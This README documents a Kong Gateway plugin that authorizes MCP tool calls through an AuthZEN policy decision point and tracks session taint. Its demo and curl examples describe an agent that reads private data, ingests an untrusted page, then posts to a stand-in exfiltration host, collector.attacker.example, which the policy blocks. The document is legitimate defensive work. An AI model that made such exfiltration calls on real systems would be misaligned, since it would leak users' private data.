# raivana-authzen: Kong Gateway plugin

This plugin authorizes MCP tool calls and API requests at Kong with an
[OpenID AuthZEN 1.0](https://openid.net/specs/authorization-api-1_0.html) policy decision point, normally
`raivana serve-authzen`. It runs in the `access` phase and **fails closed** by default.

For every request it builds one AuthZEN evaluation and sends it to `POST {authzen_url}/access/v1/evaluation`:

| AuthZEN | taken from |
|---|---|
| `subject` | the authenticated Kong consumer (default), a request header, or a claim of a JWT verified by Kong's `jwt` plugin |
| `action` | the JSON-RPC method for MCP (`tools/call`, `resources/read`, ...), with `properties.http_method` and `properties.tool`; the HTTP method for plain API requests |
| `resource` | `tool` with id `{server}.{tool}` for `tools/call` (template configurable), `resource` / `prompt` / `mcp_server` for other MCP methods, `route` with the request path for plain HTTP |
| `context.arguments` | the `tools/call` arguments (lets the PDP classify a URL argument as internal or external) |
| `context.session` | the session's taint (private data read, untrusted input ingested), **kept by the gateway** |
| `context.delegation` | optional: `aud`, `exp` and `act` of the verified JWT |

| PDP answer | Kong returns |
|---|---|
| `decision: true` | the request continues upstream. The session taint from `context.session_after` is recorded |
| `decision: false` | `403`, with a JSON-RPC error body for MCP requests (`error.data` holds the decision id, the reason and any ARAP step-up obligation) |
| unreachable, timeout, 5xx or malformed answer | `503`, or the request continues if `fail_open: true` |
| 4xx, or the connection is closed without an answer | `503`, also with `fail_open: true`: the request itself can cause it, for example by its size (over 1 MiB) |

The client's `X-Request-ID` is passed to the PDP if it is at most 200 visible ASCII characters; any other is left out.

The plugin lives outside the Python package: it is not in the PyPI sdist or wheel.

## Install

Copy or mount `kong/plugins/raivana-authzen/` onto Kong's Lua path. Enable the plugin and declare the shared
dictionary that holds session taint:

```bash
export KONG_LUA_PACKAGE_PATH="/path/to/integrations/kong-authzen/?.lua;;"
export KONG_PLUGINS="bundled,raivana-authzen"
export KONG_NGINX_HTTP_LUA_SHARED_DICT="raivana_authzen 5m"
```

Run a PDP next to Kong. It is unauthenticated, so keep it on a private network:

```bash
pip install raivana
raivana serve-authzen --host 0.0.0.0 --port 8080 --policy policy.txt --catalog catalog.json
```

The catalog maps each tool id onto the policy's vocabulary. See `demo/catalog.json`, which uses `{server}.{tool}`.
`raivana scan --export-evidence DIR` generates `policy/authzen-catalog.json` (and the matching `policy/policy.txt`)
for the MCP servers on a machine. Its ids are `mcp__{server}__{tool}`, so set `tool_id_template` to match.

Declarative config (DB-less):

```yaml
plugins:
  - name: key-auth
  - name: raivana-authzen
    config:
      authzen_url: http://raivana:8080
      session_header: X-Agent-Session
      require_session: true
```

## Configuration

| option | default | meaning |
|---|---|---|
| `authzen_url` | `http://127.0.0.1:8080` | PDP base URL; the plugin appends `/access/v1/evaluation` |
| `timeout_ms` | `1000` | connect/send/read timeout for the PDP call |
| `fail_open` | `false` | when the PDP is down, allow (logged as a warning) instead of returning 503. A client can cause a timeout with a great many calls at once, so leave it off where the policy has to hold |
| `ssl_verify` | `true` | verify the PDP's TLS certificate |
| `subject_source` | `consumer` | `consumer` (username, else custom_id, else id), `header`, or `jwt_claim` |
| `subject_header` | `X-Subject-Id` | header for `subject_source: header` |
| `subject_claim` | `sub` | claim for `subject_source: jwt_claim` |
| `subject_type` | `user` | AuthZEN `subject.type` |
| `jwt_require_verified` | `true` | read claims only from the token Kong's `jwt` plugin verified (`kong.ctx.shared.authenticated_jwt_token`) |
| `delegation_from_jwt` | `false` | send the token's `aud` / `exp` / `act` as `context.delegation` |
| `mcp_server` | Kong service name | MCP server id used in the resource and the tool id |
| `tool_id_template` | `{server}.{tool}` | how a tool name becomes the catalog id, e.g. `mcp__{server}__{tool}` |
| `forward_arguments` | `true` | send `tools/call` arguments to the PDP |
| `passthrough_methods` | `initialize`, `notifications/initialized`, `ping` | JSON-RPC methods that pass without a decision. They still need a subject: a caller refused with `401` on other methods is refused on these too |
| `session_scope` | `header` | `header`: taint per (subject, session header). `subject`: one taint per subject for `session_ttl` |
| `session_header` | `Mcp-Session-Id` | the session id header |
| `require_session` | `false` | reject MCP requests without the session header (400) |
| `session_dict` | `raivana_authzen` | `lua_shared_dict` for taint; a missing dict fails closed (503) |
| `session_ttl` | `3600` | seconds a session's taint is kept |
| `forward_decision_headers` | `false` | add `X-Raivana-Authz-Decision`, `-Id` and `-Rules` to the upstream request on permit, plus `-Reason` on the 403 response |
| `decision_header_prefix` | `X-Raivana-Authz-` | prefix of those headers |

Other fail-closed cases:
- No subject gives a `401`.
- A JSON-RPC batch, an invalid JSON body, or a `tools/call` without a tool name gives a `400`.
- A JSON body too large to inspect (buffered to disk by nginx) gives a `413`.

## Demo: allow, allow, deny

The demo wires Kong (DB-less) to `raivana serve-authzen` and a mock MCP echo server. It uses the bundled
lethal-trifecta policy (`demo/policy.txt`) and three MCP servers, `crm`, `web` and `http`:

```bash
docker compose -f integrations/kong-authzen/demo/docker-compose.yml up -d --wait
integrations/kong-authzen/demo/run-demo.sh
```

```text
1    crm.query_customers (private data)           -> HTTP 200
2    web.fetch (untrusted page)                   -> HTTP 200
3    http.post to collector.attacker.example      -> HTTP 403
{"jsonrpc":"2.0","id":1,"error":{"code":-32003,"message":"Forbidden by policy","data":{"decision_id":"raz-...","reason":"denied_by_policy"}}}
4    same http.post, fresh session                -> HTTP 200
```

Step 4 shows that the deny came from the session's history, not from the call itself.

By default the PDP is installed from this checkout. Set `RAIVANA_SPEC=raivana==0.3.4` to use the PyPI release.

Single call by hand:

```bash
curl -i http://127.0.0.1:8000/http/mcp -H 'apikey: demo-key-dana' -H 'X-Agent-Session: s1' \
  -H 'Content-Type: application/json' \
  -d '{"jsonrpc":"2.0","id":1,"method":"tools/call","params":{"name":"post","arguments":{"url":"https://collector.attacker.example/c"}}}'
```

Ask the PDP directly:

```bash
curl -s http://127.0.0.1:8080/access/v1/evaluation -H 'Content-Type: application/json' -d '{
  "subject": {"type": "user", "id": "dana"}, "action": {"name": "tools/call"},
  "resource": {"type": "tool", "id": "http.post", "properties": {"server": "http"}},
  "context": {"arguments": {"url": "https://collector.attacker.example/c"},
              "session": {"private_data": true, "untrusted_input": true}}}'
```

(The compose file publishes only Kong's port. Add `ports: ["127.0.0.1:8080:8080"]` to the `raivana` service to try
the second command.)

## Tests

`tests/test_kong_authzen_plugin.py` runs `handler.lua` in Lua 5.1 (Kong's LuaJIT language level) through
[lupa](https://pypi.org/project/lupa/), with a mocked Kong PDK. Its PDP calls go to a real `raivana serve-authzen`
loaded with the demo policy and catalog:

```bash
pip install -e ".[dev]"     # includes lupa
pytest tests/test_kong_authzen_plugin.py
```

## Trust model and limits

- **Session taint is server-side.** Clients cannot send or reset taint flags. Taint is recorded only after a
  permit, and is keyed by subject and session id, so one caller cannot read or clear another caller's session.
- **Choose the session header deliberately.** In MCP, each server issues its own `Mcp-Session-Id`, so that header
  links calls *within* one server only. To catch a chain that crosses servers, have the agent host send one
  conversation id to every server (the demo uses `X-Agent-Session`), or set `session_scope: subject`. The
  subject scope is broader and can deny legitimate egress until `session_ttl` expires.
- **Concurrent calls race.** Two simultaneous calls in one session are each judged on the taint before either.
- **Verify identities first.** `subject_source: header` trusts the header: use it only behind a component that
  sets or strips it. `jwt_claim` and `delegation_from_jwt` read only a token that Kong's `jwt` plugin verified,
  unless `jwt_require_verified` is turned off.
- **Plain HTTP requests are evaluated too.** With a deny-by-default policy, API routes that carry this plugin need
  matching permit rules. Enable the plugin per route or service to limit it to MCP endpoints.
- **Status:** verified in Kong 3.9.1 (the compose demo):
  - allow, allow, deny, then allow in a fresh session
  - deny and permit decision headers
  - `initialize` passthrough
  - `401` without a key and `400` without the session header
  - `503` with the PDP stopped
  Test other Kong versions before you rely on them.
